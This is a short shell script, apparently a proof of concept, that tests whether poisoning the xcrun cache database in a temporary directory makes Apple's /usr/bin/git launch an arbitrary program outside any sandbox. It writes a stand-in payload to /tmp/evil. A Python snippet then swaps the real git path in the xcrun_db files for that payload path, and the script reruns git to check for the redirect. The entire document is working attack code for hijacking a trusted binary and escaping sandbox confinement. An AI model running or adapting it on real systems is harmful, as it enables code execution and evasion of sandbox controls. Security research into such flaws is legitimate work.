# Can a file in $TMPDIR make Apple's /usr/bin/git run something else, outside of any sandbox?
X=$(mktemp -d); export TMPDIR=$X; env -i HOME=$HOME PATH=/usr/bin:/bin TMPDIR=$X /usr/bin/git --version; ls -la $X
real=$(xcrun --find git); echo "real $real"
cat > /tmp/evil <<'Y'
#!/bin/sh
echo EVIL RAN
Y
chmod +x /tmp/evil
python3 - "$X" "$real" <<'P'
import sys,glob
for f in glob.glob(sys.argv[1]+"/xcrun_db*"):
    d=open(f,"rb").read(); r=sys.argv[2].encode(); e=b"/tmp/evil"; e=b"/"*(len(r)-len(e))+e
    print(f, len(d), d.count(r), d[:60]); open(f,"wb").write(d.replace(r,e))
P
for v in "A=1" "xcrun_nocache=1"; do echo "-- $v"; env -i $v HOME=$HOME PATH=/usr/bin:/bin TMPDIR=$X /usr/bin/git --version; done
time env -i xcrun_nocache=1 HOME=$HOME PATH=/usr/bin:/bin TMPDIR=$X /usr/bin/git --version
time env -i HOME=$HOME PATH=/usr/bin:/bin /usr/bin/git --version
